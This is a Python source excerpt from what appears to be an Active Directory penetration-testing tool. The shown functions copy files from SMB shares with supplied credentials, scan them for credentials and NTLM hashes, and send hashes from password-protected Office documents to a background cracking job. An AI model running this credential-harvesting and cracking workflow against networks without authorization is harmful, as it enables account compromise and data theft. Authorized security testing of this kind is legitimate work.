        "ai_attempted": ai_attempted,
        "ai_success": ai_success,
        "budget_cut_shares": len(_download_cut_shares(download_result)),
        "review_files_not_kept": retention.review_not_kept,
    }


def _run_post_mapping_deterministic_share_secret_scan(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    phase: str,
    backend_context: dict[str, Any],
    analysis_context: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Run one production deterministic rclone credential phase."""
    from adscan_internal.services.smb_rclone_phase_cache_service import (
        SMBRclonePhaseCacheService,
    )

    phase_profile = str(
        get_sensitive_phase_definition(phase).get("profile", "")
    ).strip()
    if not phase_profile:
        return {"completed": False, "credential_findings": 0, "phase": phase}

    phase_root_abs = os.path.join(
        str(backend_context.get("run_root_abs", "") or ""), phase
    )
    analysis_context = analysis_context or {}
    marked_phase_label = mark_sensitive(
        str(get_sensitive_phase_definition(phase).get("label", phase)),
        "text",
    )
    print_info(
        f"Running deterministic share analysis ({marked_phase_label}) via the share reader."
    )
    max_document_file_size_bytes = get_sensitive_phase_max_file_size_bytes(phase)
    cache_enabled = (
        policy_settings.policy_environment(shell) is not None
        and str(backend_context.get("mode", "") or "").strip() == "mapped"
    )
    cache_service = SMBRclonePhaseCacheService()
    cache_paths = _resolve_smb_rclone_phase_cache_paths(
        shell,
        domain=domain,
        username=username,
        phase=phase,
    )
    ai_history_path = _resolve_smb_loot_ai_history_path(
        shell,
        domain=domain,
        username=username,
        phase=phase,
        backend="rclone",
    )
    loot_dir = (
        cache_paths["loot_dir"]
        if cache_enabled
        else os.path.join(phase_root_abs, "loot")
    )
    manifest_dir = os.path.join(phase_root_abs, "manifests")
    os.makedirs(loot_dir, exist_ok=True)
    os.makedirs(manifest_dir, exist_ok=True)
    disk_budget_bytes = resolve_download_budget_bytes(loot_dir)

    cache_entries: list[Any] = []
    cache_signature = ""
    candidate_files = 0
    review_findings: dict[str, list[tuple[Any, Any, Any, Any, Any]]] = {}
    structured_stats: dict[str, Any] = {}
    # Documents above the phase's size cap are never copied; the listing names
    # them so the review declares them instead of dropping them in silence.
    oversize_documents: list[dict[str, Any]] = []

    if str(backend_context.get("mode", "")) == "mapped":
        aggregate_map_path = str(
            backend_context.get("aggregate_map_path", "") or ""
        ).strip()
        cache_entries = cache_service.resolve_candidate_entries_from_aggregate(
            aggregate_map_path=aggregate_map_path,
            hosts=hosts,
            shares=shares,
            extensions=get_sensitive_file_extensions(phase_profile),
            max_file_size_bytes=max_document_file_size_bytes,
            oversize_out=oversize_documents,
        )
        cache_signature = cache_service.build_phase_signature(
            phase=phase,
            entries=cache_entries,
            max_file_size_bytes=max_document_file_size_bytes,
        )
        reused_result = _try_reuse_cached_rclone_credential_phase(
            shell=shell,
            domain=domain,
            phase=phase,
            username=username,
            hosts=hosts,
            shares=shares,
            loot_dir=loot_dir,
            cache_paths=cache_paths,
            cache_enabled=cache_enabled,
            cache_entries=cache_entries,
            cache_signature=cache_signature,
            cache_service=cache_service,
            analysis_context=analysis_context,
        )
        if reused_result is not None:
            return reused_result
    stream_review = _share_stream_review_for_phase(
        shell=shell,
        phase=phase,
        loot_dir=loot_dir,
        analysis_context=analysis_context,
    )
    # A document above the phase's size cap is still reviewed when the review
    # reads it in ranges (an Office Open XML or OpenDocument container: its text
    # members only) or whole in memory (a PDF or another format its decoders read
    # only whole, up to their in-memory limit): it leaves the oversize list and
    # joins the paths the reader takes. The rest stay declared as unread.
    ranged_paths: dict[tuple[str, str], list[str]] = {}
    if stream_review is not None and oversize_documents:
        still_oversize: list[dict[str, Any]] = []
        expected_ranged: list[str] = []
        expected_whole: list[str] = []
        for entry in oversize_documents:
            remote_path = str(entry.get("remote_path") or "")
            size = int(entry.get("size") or 0)
            if stream_review.remote(remote_path, size):
                expected_ranged.append(remote_path)
            elif stream_review.takes_whole(remote_path, size):
                expected_whole.append(remote_path)
            else:
                still_oversize.append(entry)
                continue
            ranged_paths.setdefault((str(entry["host"]), str(entry["share"])), []).append(remote_path)
        oversize_documents = still_oversize
        stream_review.expect_ranged(expected_ranged)
        stream_review.expect_whole(expected_whole)
    try:
        download_result = _run_rclone_credential_phase_download(
            shell=shell,
            domain=domain,
            shares=shares,
            hosts=hosts,
            share_map=share_map,
            username=username,
            password=password,
            phase_profile=phase_profile,
            loot_dir=loot_dir,
            manifest_dir=manifest_dir,
            cache_enabled=cache_enabled,
            cache_paths=cache_paths,
            backend_context=backend_context,
            max_document_file_size_bytes=max_document_file_size_bytes,
            disk_budget_bytes=disk_budget_bytes,
            review=stream_review,
            ranged_paths=ranged_paths,
        )
    finally:
        # Every in-memory analysis completed with the reads; the workers stop here
        # on success, failure and an operator stop alike.
        if stream_review is not None:
            stream_review.close()
    if not bool(download_result.get("success")):
        return {"completed": False, "credential_findings": 0, "phase": phase}
    # A listing read (no map) names the documents it left above the cap itself.
    if phase == SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS:
        oversize_documents = [*oversize_documents, *(download_result.get("oversize_entries") or [])]
    if oversize_documents:
        download_result = {**download_result, "oversize_documents": oversize_documents}

    candidate_files = (
        stream_review.files_reviewed_total()
        if stream_review is not None
        else _count_files_under_path(loot_dir)
    )
    analysis_engine = _select_loot_credential_analysis_engine(
        shell=shell,
        analysis_context=analysis_context,
        phase=phase,
        phase_label=str(get_sensitive_phase_definition(phase).get("label", phase)),
        candidate_files=candidate_files,
    )
    if stream_review is not None and analysis_engine in {
        _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW,
        _SMB_LOOT_ANALYSIS_ENGINE_BOTH,
    }:
        review_findings = stream_review.finish()
        _report_share_stream_review(stream_review, phase=phase)
    if stream_review is not None:
        download_result = {
            **download_result,
            "documents_reviewed_in_memory": stream_review.stats.documents_not_kept,
            "files_reviewed_in_memory_not_kept": max(
                0, stream_review.stats.files_reviewed - stream_review.stats.files_kept
            ),
        }
    elif analysis_engine in {
        _SMB_LOOT_ANALYSIS_ENGINE_SECRET_REVIEW,
        _SMB_LOOT_ANALYSIS_ENGINE_BOTH,
    }:
        review_findings = _review_share_path_with_scope(
            path_to_scan=loot_dir,
            benchmark_scope=(
                SMB_SENSITIVE_BENCHMARK_SCOPE_BINARY_ONLY
                if phase == SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS
                else SMB_SENSITIVE_BENCHMARK_SCOPE_TEXT_ONLY
            ),
        )
    structured_stats = (
        structured_stats
        or shell._get_spidering_service().process_local_structured_files(
            root_path=loot_dir,
            phase=phase,
            domain=domain,
            source_hosts=hosts,
            source_shares=shares,
            auth_username=username,
            apply_actions=True,
        )
    )
    total_findings, files_with_findings = _count_grouped_credential_findings(
        review_findings
    )
    finalized_result = _finalize_rclone_credential_phase(
        shell=shell,
        domain=domain,
        phase=phase,
        hosts=hosts,
        shares=shares,
        username=username,
        loot_dir=loot_dir,
        candidate_files=candidate_files,
        analysis_context=analysis_context,
        ai_history_path=ai_history_path,
        review_findings=review_findings,
        structured_stats=structured_stats,
        download_result=download_result,
    )
    # A phase cut at the disk bound is not cached: the next review reads it
    # again instead of reusing a partial result.
    if (
        cache_enabled
        and cache_entries
        and not _download_cut_shares(download_result)
        and not _download_size_cut_shares(download_result, phase=phase)
    ):
        cache_service.write_cache_manifest(
            manifest_path=cache_paths["manifest_path"],
            phase=phase,
            signature=cache_signature,
            candidate_files=candidate_files,
            extra={
                "findings": cache_service.serialize_grouped_findings(
                    review_findings
                ),
                "structured_stats": structured_stats,
                "total_findings": int(total_findings),
                "files_with_findings": int(files_with_findings),
            },
        )
    return finalized_result


def _print_analyzed_no_findings_preview(
    *,
    loot_dir: str,
    loot_rel: str,
    candidate_files: int,
    phase_label: str | None = None,
    preview_limit: int = 5,
    reviewed_in_memory: int | None = None,
) -> list[str]:
    """Print a compact preview of analyzed files when no credentials were extracted.

    Returns the local paths it recommends a manual look at.
    """
    return render_no_extracted_findings_preview(
        loot_dir=loot_dir,
        loot_rel=loot_rel,
        analyzed_count=int(candidate_files or 0),
        category="credential",
        phase_label=phase_label,
        preview_limit=preview_limit,
        reviewed_in_memory=reviewed_in_memory,
    )


def _download_cut_shares(download_result: dict[str, Any] | None) -> list[Any]:
    """The shares a phase's copy left part-read at its disk bound."""
    if not isinstance(download_result, dict):
        return []
    return list(download_result.get("budget_cut_shares") or [])


def _download_size_cut_shares(download_result: dict[str, Any] | None, *, phase: str) -> list[Any]:
    """The shares a heavy-artifact copy left part-read at the memory-dump size limit.

    Only the heavy phase: the document phase declares its files above the size
    cap one by one, through the unread-documents stage.
    """
    if phase != SMB_SENSITIVE_SCAN_PHASE_HEAVY_ARTIFACTS or not isinstance(download_result, dict):
        return []
    return list(download_result.get("size_cut_shares") or [])


def _structured_evidence_sources(structured_stats: dict[str, Any] | None) -> dict[str, Any]:
    """The part of a structured-file pass's stats that names evidence files.

    ``review_paths`` is left out on purpose: those files are kept for a manual
    look under their own cap, not as evidence.
    """
    stats = structured_stats if isinstance(structured_stats, dict) else {}
    return {
        "evidence_paths": list(stats.get("evidence_paths") or []),
        "ntlm_hash_findings": list(stats.get("ntlm_hash_findings") or []),
    }


def _share_content_state_dir(shell: Any, domain: str) -> str:
    """The domain's SMB folder, where the share content review state lives."""
    return domain_path(
        shell._get_workspace_cwd(),
        shell.domains_dir,
        domain,
        shell.smb_dir,
    )


def _retain_reviewed_share_content(
    shell: Any,
    *,
    domain: str,
    phase: str,
    loot_dir: str,
    evidence_sources: tuple[Any, ...],
    review_sources: tuple[Any, ...] = (),
    download_result: dict[str, Any] | None = None,
    preserve_dirs: tuple[str, ...] = (),
    auth_username: str = "",
) -> RetentionResult:
    """Prune a reviewed phase's copies to what the policy keeps, and declare gaps.

    The one seam every share-content phase ends through, once its results are
    reported (the analyzers and renderers read the copies): prune and record the
    copies for expiry through the retention SSOT
    (:func:`~adscan_internal.services.share_content_retention.retain_reviewed_content`),
    then record the phase's coverage (shares its copy left part-read at the disk
    bound, files a manual look needed that were not kept). Never raises:
    retention must not break a review that already produced its findings.
    """
    phase_label = str(get_sensitive_phase_definition(phase).get("label", phase))
    try:
        download = download_result if isinstance(download_result, dict) else {}
        # Before pruning: the credential scanner returns nothing for a document
        # protected with a password, damaged, or above the size cap, so each one
        # is found here, kept (a protected one is evidence) and declared.
        readability = assess_copied_documents(
            loot_dir,
            oversize=download.get("oversize_documents") or (),
            oversize_unnamed=(
                int(download.get("oversize_unnamed") or 0)
                if phase == SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS
                else 0
            ),
            read_in_memory=int(download.get("documents_reviewed_in_memory") or 0),
        )
        if phase == SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS:
            # The document phase hands its files to the credential scanner,
            # which skips a protected one: each protected Office file's hash is
            # extracted here and handed to the background cracking job. The
            # phase does not wait for it (CLAUDE.md, background-job subsystem).
            extract, enqueue = office_recovery_hooks(shell, domain=domain, phase=phase)
            recover_protected_documents(
                readability,
                extract=extract,
                enqueue=enqueue,
                should_stop=lambda: scan_control().should_stop(),
            )
        announce_unread_documents(readability, phase_label=phase_label)
        result = retain_reviewed_content(
            shell,
            domain=domain,
            loot_dir=loot_dir,
            phase_label=phase_label,
            evidence_sources=(
                *evidence_sources,
                readability.paths(UNREAD_PROTECTED),
            ),
            review_sources=(*review_sources, readability.paths(UNREAD_DAMAGED)),
            preserve_dirs=preserve_dirs,
        )
        record_unread_documents(
            shell,
            domain=domain,
            state_dir=_share_content_state_dir(shell, domain),
            phase=phase,
            result=readability,
            reviewed_by=auth_username,
        )
        settle_inline_document_cracks(shell, readability)
        cut = _download_cut_shares(download)
        announce_budget_reached(
            phase_label=phase_label,
            partial=len(cut),
            budget_bytes=int(download.get("disk_budget_bytes") or 0),
        )
        size_cut = _download_size_cut_shares(download, phase=phase)
        if size_cut:
            skipped = int(download.get("files_skipped_size") or 0)
            print_warning(
                f"Share review ({mark_sensitive(phase_label, 'text')}): {skipped:,} memory "
                f"{'dump was' if skipped == 1 else 'dumps were'} above the "
                f"{resolve_memory_dump_max_bytes() // (1024 * 1024):,} MiB limit and not read "
                f"({MEMORY_DUMP_MAX_MB_ENV} raises it). The report states this as a coverage gap."
            )
            cut = list(dict.fromkeys([*map(tuple, cut), *map(tuple, size_cut)]))
        record_share_content_outcome(
            shell,
            domain=domain,
            state_dir=_share_content_state_dir(shell, domain),
            phase=phase,
            shares=list(download.get("reviewed_shares") or []),
            partial_shares=cut,
            review_not_kept=result.review_not_kept,
        )
        return result
    except Exception as exc:  # noqa: BLE001 - retention never breaks a finished review
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning(
            f"Could not prune the reviewed copies of {mark_sensitive(phase_label, 'text')}; "
            "they stay in the workspace until it is deleted."
        )
        return RetentionResult()


def _collect_loot_file_preview(*, loot_dir: str, preview_limit: int = 5) -> list[str]:
    """Return a deterministic preview of files downloaded for one loot phase."""
    return collect_loot_file_preview(
        loot_dir=loot_dir,
        preview_limit=preview_limit,
    )


def _artifact_ranged_review(
    *,
    spidering_service: Any,
    domain: str,
    hosts: list[str],
    shares: list[str],
    username: str,
    keep_copies: bool,
) -> Any:
    """The heavy phase's review: each ZIP archive is read in ranges and processed here.

    ``None`` with ``ADSCAN_SHARE_REVIEW_COPY_FIRST=1`` (every archive copied first).

    The processing runs on this thread (it prints, may prompt and applies what it
    finds) while the read runs in a worker thread
    (``services/share_artifact_review``). Each processed archive counts in the
    share content analysis stage; past its memory line an archive is not
    analysed and is declared with the rest.
    """
    from adscan_internal.services.share_artifact_review import (  # noqa: PLC0415
        NOT_ANALYSED,
        ShareArtifactRangedReview,
    )
    from adscan_internal.services.share_content_analysis_bounds import (  # noqa: PLC0415
        analysis_should_stop,
        mark_analysis_skipped,
        register_analysis_files,
    )
    from adscan_internal.services.share_foreground import ForegroundPump  # noqa: PLC0415

    if os.environ.get("ADSCAN_SHARE_REVIEW_COPY_FIRST", "").strip() == "1":
        return None

    def _process(destination: str, remote: Any) -> Any:
        if analysis_should_stop():
            mark_analysis_skipped([destination])
            return NOT_ANALYSED
        register_analysis_files([destination])
        record = spidering_service.process_found_file(
            destination,
            domain,
            "ext",
            source_hosts=hosts,
            source_shares=shares,
            auth_username=username,
            enable_legacy_zip_callbacks=False,
            apply_actions=True,
            archive_source=remote,
        )
        return record

    return ShareArtifactRangedReview(process=_process, pump=ForegroundPump(), keep_copies=keep_copies)


def _report_artifact_ranged_review(review: Any, *, phase: str) -> None:
    """One debug line: what the heavy phase read in ranges and kept."""
    stats = review.stats
    print_info_debug(
        f"share artifact review ({phase}): archives_read_in_ranges={stats.archives_read_in_ranges} "
        f"archives_kept={stats.archives_kept} archives_not_analysed={stats.archives_not_analysed} "
        f"bytes_read_in_ranges={stats.bytes_read_in_ranges} archive_bytes={stats.archive_bytes}"
    )


def _run_post_mapping_deterministic_rclone_artifact_scan(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
    username: str,
    password: str,
    phase: str,
    backend_context: dict[str, Any],
) -> dict[str, Any]:
    """Run one production deterministic rclone artifact phase."""
    from adscan_internal.services.smb_rclone_phase_cache_service import (
        SMBRclonePhaseCacheService,
    )
    from adscan_internal.services.share_mapping_service import ShareMappingService

    phase_root_abs = os.path.join(
        str(backend_context.get("run_root_abs", "") or ""), phase
    )
    phase_label = str(get_sensitive_phase_definition(phase).get("label", phase))
    print_info(
        f"Running deterministic share analysis ({mark_sensitive(phase_label, 'text')}) via the share reader."
    )
    cache_enabled = (
        policy_settings.policy_environment(shell) is not None
        and str(backend_context.get("mode", "") or "").strip() == "mapped"
    )
    cache_service = SMBRclonePhaseCacheService()
    cache_paths = _resolve_smb_rclone_phase_cache_paths(
        shell,
        domain=domain,
        username=username,
        phase=phase,
    )
    loot_dir = (
        cache_paths["loot_dir"]
        if cache_enabled
        else os.path.join(phase_root_abs, "loot")
    )
    manifest_dir = os.path.join(phase_root_abs, "manifests")
    os.makedirs(loot_dir, exist_ok=True)
    os.makedirs(manifest_dir, exist_ok=True)
    disk_budget_bytes = resolve_download_budget_bytes(loot_dir)
    spidering_service = shell._get_spidering_service()
    # An artifact is analysed one file at a time, so a policy that keeps no copy
    # drops each one as its own analysis ends rather than at the end of the phase.
    retention_plan = retention_plan_for_shell(shell)
    ranged_review = _artifact_ranged_review(
        spidering_service=spidering_service,
        domain=domain,
        hosts=hosts,
        shares=shares,
        username=username,
        keep_copies=not retention_plan.discards_immediately,
    )
    cache_entries: list[Any] = []
    cache_signature = ""
    if str(backend_context.get("mode", "")) == "mapped":
        aggregate_map_path = str(
            backend_context.get("aggregate_map_path", "") or ""
        ).strip()
        share_mapping_service = ShareMappingService()
        cache_entries = cache_service.resolve_candidate_entries_from_aggregate(
            aggregate_map_path=aggregate_map_path,
            hosts=hosts,
            shares=shares,
            extensions=get_sensitive_phase_extensions(phase),
        )
        cache_signature = cache_service.build_phase_signature(
            phase=phase,
            entries=cache_entries,
        )
        if cache_enabled and cache_entries:
            cache_payload = cache_service.load_cache_manifest(
                manifest_path=cache_paths["manifest_path"]
            )
            cache_ok, cache_reason = cache_service.cache_payload_is_reusable(
                manifest_payload=cache_payload,
                expected_signature=cache_signature,
                required_paths=[loot_dir],
            )
            if cache_ok:
                dev_cache_action = _select_dev_cache_action(
                    shell=shell,
                    title="SMB share phase cache:",
                    summary_lines=[
                        f"Phase: {phase_label}",
                        f"Principal: {username}",
                        f"Cache: {cache_paths['cache_root_rel']}",
                        f"Artifacts: {int(cache_payload.get('artifact_hits', 0) or 0) if isinstance(cache_payload, dict) else 0}",
                    ],
                )
                if dev_cache_action == "refresh":
                    print_info(
                        "Refreshing deterministic share artifact phase because dev mode requested a new run."
                    )
                else:
                    artifact_records = _deserialize_cached_artifact_records(
                        list(cache_payload.get("artifact_records") or [])
                        if isinstance(cache_payload, dict)
                        else []
                    )
                    artifact_hits = (
                        int(cache_payload.get("artifact_hits", 0) or 0)
                        if isinstance(cache_payload, dict)
                        else 0
                    )
                    loot_rel = os.path.relpath(loot_dir, shell._get_workspace_cwd())
                    from adscan_internal.services.windows_loot_cache_service import (
                        resolve_loot_cache_age_seconds as _resolve_loot_cache_age,
                    )

                    _manifest_age = _resolve_loot_cache_age(cache_paths["manifest_path"])
                    if _manifest_age is None:
                        _manifest_age = _resolve_smb_mapping_cache_age_seconds(
                            str(cache_payload.get("generated_at") or "").strip()
                            if isinstance(cache_payload, dict) else ""
                        )
                    cache_age_seconds = _manifest_age
                    cache_age_label = (
                        f"{cache_age_seconds:.0f}s old"
                        if cache_age_seconds is not None
                        else "age unknown"
                    )
                    print_info(
                        "Reusing cached deterministic share phase outputs for "
                        f"{mark_sensitive(phase_label, 'text')} ({artifact_hits} files, {cache_age_label}, "
                        f"loot={mark_sensitive(cache_paths['cache_root_rel'], 'path')})."
                    )
                    if not artifact_records:
                        print_info(
                            f"No artifact candidates were detected for phase {phase_label}."
                        )
                    else:
                        report_path = _persist_artifact_processing_report(
                            phase_root_abs=cache_paths["cache_root_abs"],
                            records=artifact_records,
                        )
                        _render_artifact_processing_summary(
                            shell,
                            phase_label=phase_label,
                            records=artifact_records,
                            report_path=report_path,
                        )
                        if artifact_records_extracted_nothing(artifact_records):
                            render_no_extracted_findings_preview(
                                loot_dir=loot_dir,
                                loot_rel=loot_rel,
                                analyzed_count=artifact_hits,
                                category="artifact",
                                phase_label=phase_label,
                                preview_limit=5,
                            )
                    print_info(
                        "Deterministic share artifact summary: "
                        f"phase={mark_sensitive(phase_label, 'text')} "
                        f"artifact_hits={artifact_hits} "
                        f"loot={mark_sensitive(loot_rel, 'path')} "
                        f"cache={mark_sensitive('reused', 'text')}"
                    )
                    return {
                        "completed": True,
                        "artifact_hits": artifact_hits,
                        "phase": phase,
                        "loot_dir": loot_dir,
                        "cache_reused": True,
                    }
            print_info_debug(
                "Deterministic share artifact cache not reused: "
                f"phase={mark_sensitive(phase_label, 'text')} reason={mark_sensitive(cache_reason, 'text')}"
            )
        grouped_remote_paths = (
            share_mapping_service.resolve_candidate_remote_paths_from_aggregate(
                aggregate_map_path=aggregate_map_path,
                hosts=hosts,
                shares=shares,
                extensions=get_sensitive_phase_extensions(phase),
            )
        )
        if cache_enabled:
            shutil.rmtree(loot_dir, ignore_errors=True)
            os.makedirs(loot_dir, exist_ok=True)
        download_result = _run_share_copy_mapped_loot_download(
            shell=shell,
            domain=domain,
            username=username,
            password=password,
            grouped_remote_paths=grouped_remote_paths,
            loot_dir=loot_dir,
            manifest_dir=manifest_dir,
            mostly_small_files=False,
            operation_label="deterministic mapped artifact scan",
            max_size_bytes=get_sensitive_phase_max_file_size_bytes(phase),
            disk_budget_bytes=disk_budget_bytes,
            review=ranged_review,
        )
    else:
        target_pairs = _resolve_share_host_share_targets(
            shell=shell,
            domain=domain,
            hosts=hosts,
            shares=shares,
            share_map=share_map,
        )
        download_result = _run_share_copy_loot_download(
            shell=shell,
            domain=domain,
            username=username,
            password=password,
            target_pairs=target_pairs,
            loot_dir=loot_dir,
            extensions=get_sensitive_phase_extensions(phase),
            mostly_small_files=False,
            operation_label="deterministic artifact scan",
            max_size_bytes=get_sensitive_phase_max_file_size_bytes(phase),
            disk_budget_bytes=disk_budget_bytes,
            review=ranged_review,
        )
    if not bool(download_result.get("success")):
        return {"completed": False, "artifact_hits": 0, "phase": phase}

    # Archives read in ranges were processed during the read; a kept one is in
    # the loot tree now and is not processed twice.
    artifact_records: list[ArtifactProcessingRecord] = []
    artifact_files = _list_files_under_path(loot_dir)
    ranged_count = 0
    if ranged_review is not None:
        artifact_records.extend(ranged_review.records)
        artifact_files = [path for path in artifact_files if not ranged_review.processed(path)]
        ranged_count = ranged_review.stats.archives_read_in_ranges
        _report_artifact_ranged_review(ranged_review, phase=phase)
    from adscan_internal.services.share_content_analysis_bounds import (  # noqa: PLC0415
        analysis_should_stop,
        mark_analysis_skipped,
        register_analysis_files,
    )

    register_analysis_files(artifact_files)
    for position, file_path in enumerate(artifact_files):
        if analysis_should_stop():
            # Past the memory line: open no further file, keep what was found.
            mark_analysis_skipped(artifact_files[position:])
            break
        artifact_records.append(
            spidering_service.process_found_file(
                file_path,
                domain,
                "ext",
                source_hosts=hosts,
                source_shares=shares,
                auth_username=username,
                enable_legacy_zip_callbacks=False,
                apply_actions=True,
            )
        )
        discard_analysed_copy(file_path, loot_dir=loot_dir, plan=retention_plan)
    loot_rel = os.path.relpath(loot_dir, shell._get_workspace_cwd())
    preview_review_paths: list[str] = []
    analysed_count = len(artifact_files) + ranged_count
    if not analysed_count:
        print_info(f"No artifact candidates were detected for phase {phase_label}.")
    else:
        report_path = _persist_artifact_processing_report(
            phase_root_abs=phase_root_abs,
            records=artifact_records,
        )
        _render_artifact_processing_summary(
            shell,
            phase_label=phase_label,
            records=artifact_records,
            report_path=report_path,
        )
        if artifact_records_extracted_nothing(artifact_records) and not (
            # The preview exists so the operator can decide which copies to open
            # by hand. A policy that keeps none has already said it will not.
            retention_plan.discards_immediately
        ):
            preview_review_paths = render_no_extracted_findings_preview(
                loot_dir=loot_dir,
                loot_rel=loot_rel,
                analyzed_count=analysed_count,
                category="artifact",
                phase_label=phase_label,
                preview_limit=5,
            )
    print_info(
        "Deterministic share artifact summary: "
        f"phase={mark_sensitive(phase_label, 'text')} "
        f"artifact_hits={analysed_count} "
        f"loot={mark_sensitive(loot_rel, 'path')}"
    )
    evidence_paths, review_paths = split_artifact_records(artifact_records)
    retention = _retain_reviewed_share_content(
        shell,
        domain=domain,
        phase=phase,
        loot_dir=loot_dir,
        evidence_sources=(evidence_paths,),
        review_sources=(review_paths, preview_review_paths),
        download_result=download_result,
    )
    # A phase cut at the disk bound is not cached: the next review reads it
    # again instead of reusing a partial result.
    if (
        cache_enabled
        and cache_entries
        and not _download_cut_shares(download_result)
        and not _download_size_cut_shares(download_result, phase=phase)
    ):
        cache_service.write_cache_manifest(
            manifest_path=cache_paths["manifest_path"],
            phase=phase,
            signature=cache_signature,
            candidate_files=analysed_count,
            extra={
                "artifact_hits": analysed_count,
                "artifact_records": cache_service.serialize_artifact_records(
                    artifact_records
                ),
            },
        )
    return {
        "completed": True,
        "artifact_hits": analysed_count,
        "phase": phase,
        "loot_dir": loot_dir,
        "cache_reused": False,
        "budget_cut_shares": len(_download_cut_shares(download_result)),
        "review_files_not_kept": retention.review_not_kept,
    }


def _select_post_mapping_sensitive_data_method(
    *,
    shell: Any,
    ai_configured: bool,
    domain: str | None = None,
    username: str | None = None,
    password: str | None = None,
) -> str | None:
    """Select sensitive-data analysis mode for SMB share workflows.

    Acquisition backend UX stays hidden here. We only ask whether the user
    wants to search share loot at all; the credential analysis engine is
    selected later, after loot is available locally.
    """
    if getattr(shell, "auto", False):
        selected = _resolve_default_deterministic_share_analysis_method(
            shell,
            domain=domain,
            username=username,
            password=password,
        )
        return _normalize_sensitive_data_method_for_smb_auth(
            shell,
            domain=domain,
            username=username,
            selected_method=selected,
        )
    selector = getattr(shell, "_questionary_select", None)
    if not callable(selector):
        print_info_debug(
            "Post-mapping selector unavailable; defaulting to deterministic share analysis."
        )
        return _select_deterministic_share_analysis_method(
            shell,
            domain=domain,
            username=username,
            password=password,
        )

    primary_options = [
        "Search for credentials in share loot",
        "Skip sensitive-data analysis",
    ]
    primary_idx = _prompt_events.ask_as("smb.select_post_mapping_sensitive_data_method", selector)(
        "Search for credentials in SMB shares?",
        primary_options,
        default_idx=0,
    )
    if primary_idx == 1:
        return None
    return _select_deterministic_share_analysis_method(
        shell,
        domain=domain,
        username=username,
        password=password,
    )


def _select_deterministic_share_analysis_method(
    shell: Any,
    *,
    domain: str | None = None,
    username: str | None = None,
    password: str | None = None,
) -> str | None:
    """Resolve deterministic SMB share analysis backend without prompting."""
    selected_method = _resolve_default_deterministic_share_analysis_method(
        shell,
        domain=domain,
        username=username,
        password=password,
    )
    selected_method = _normalize_sensitive_data_method_for_smb_auth(
        shell,
        domain=domain,
        username=username,
        password=password,
        selected_method=selected_method,
    )
    print_info_debug(
        "Deterministic SMB backend selected automatically: "
        f"method={selected_method}"
    )
    return selected_method


def _run_post_mapping_ai_triage(
    shell: Any,
    *,
    domain: str,
    aggregate_map_abs: str,
    aggregate_map_rel: str,
    triage_username: str | None = None,
    triage_password: str | None = None,
    read_backend: str = "smb_aiosmb",
) -> bool:
    """Run AI triage on consolidated share mapping JSON after spider_plus."""
    from adscan_internal.services.share_map_ai_triage_service import (
        ShareMapAITriageService,
    )

    ai_service = shell._get_ai_service()
    if ai_service is None:
        print_info_debug("AI triage skipped: AI service is unavailable.")
        return False

    scope = _select_post_mapping_ai_scope(shell)
    if scope is None:
        print_info("AI triage skipped by user.")
        return True

    triage_service = ShareMapAITriageService()
    try:
        mapping_json = triage_service.load_full_mapping_json(
            aggregate_map_path=aggregate_map_abs
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        marked_map = mark_sensitive(aggregate_map_rel, "path")
        print_warning(
            f"AI triage skipped: could not load consolidated mapping from {marked_map}."
        )
        print_warning_debug(f"AI triage map load failure: {type(exc).__name__}: {exc}")
        return False

    active_username = ""
    if hasattr(shell, "domains_data") and isinstance(
        getattr(shell, "domains_data", None), dict
    ):
        domain_data = shell.domains_data.get(domain, {})
        if isinstance(domain_data, dict):
            active_username = str(domain_data.get("username", "")).strip()

    explicit_username = str(triage_username or "").strip()
    explicit_password = (
        str(triage_password).strip() if triage_password is not None else None
    )
    effective_username = explicit_username or active_username
    effective_password = explicit_password or ""
    is_guest_user = effective_username.lower() in {"guest", "anonymous"}
    principal_key, allowed_share_pairs = (
        triage_service.resolve_principal_allowed_shares(
            mapping_json=mapping_json,
            domain=domain,
            username=effective_username,
        )
    )
    if principal_key and allowed_share_pairs:
        total_before_scope = triage_service.count_total_file_entries(
            mapping_json=mapping_json
        )
        scoped_mapping_json = triage_service.filter_mapping_json_by_allowed_shares(
            mapping_json=mapping_json,
            allowed_share_pairs=allowed_share_pairs,
        )
        total_after_scope = triage_service.count_total_file_entries(
            mapping_json=scoped_mapping_json
        )
        mapping_json = scoped_mapping_json
        marked_principal = mark_sensitive(principal_key, "user")
        print_info_debug(
            "AI triage principal scope applied: "
            f"principal={marked_principal} "
            f"allowed_host_shares={len(allowed_share_pairs)} "
            f"files_before={total_before_scope} files_after={total_after_scope}"
        )
    elif principal_key:
        marked_principal = mark_sensitive(principal_key, "user")
        print_info_debug(
            "AI triage principal scope resolved but no READ share permissions found: "
            f"principal={marked_principal}"
        )
    elif effective_username:
        requested_principal = mark_sensitive(f"{domain}\\{effective_username}", "user")
        print_info_debug(
            "AI triage principal scope not found in share map; using full mapping: "
            f"principal={requested_principal}"
        )

    read_username = effective_username or None
    if effective_username and is_guest_user:
        read_username = resolve_smb_guest_username(shell=shell, domain=domain)

    if effective_username and effective_password:
        marked_user = mark_sensitive(effective_username, "user")
        marked_domain = mark_sensitive(domain, "domain")
        print_info_debug(
            "AI triage byte-read auth source: "
            f"user={marked_user} domain={marked_domain} source=spider_plus_run"
        )
    elif effective_username and is_guest_user:
        marked_user = mark_sensitive(effective_username, "user")
        marked_transport_user = mark_sensitive(read_username or "", "user")
        marked_domain = mark_sensitive(domain, "domain")
        print_info_debug(
            "AI triage byte-read auth source: "
            f"user={marked_user} domain={marked_domain} source=guest_session"
        )
        print_info_debug(
            "AI triage guest transport principal resolved: "
            f"logical_user={marked_user} transport_user={marked_transport_user}"
        )
    elif active_username:
        marked_user = mark_sensitive(active_username, "user")
        marked_domain = mark_sensitive(domain, "domain")
        print_info_debug(
            "AI triage byte-read auth source: "
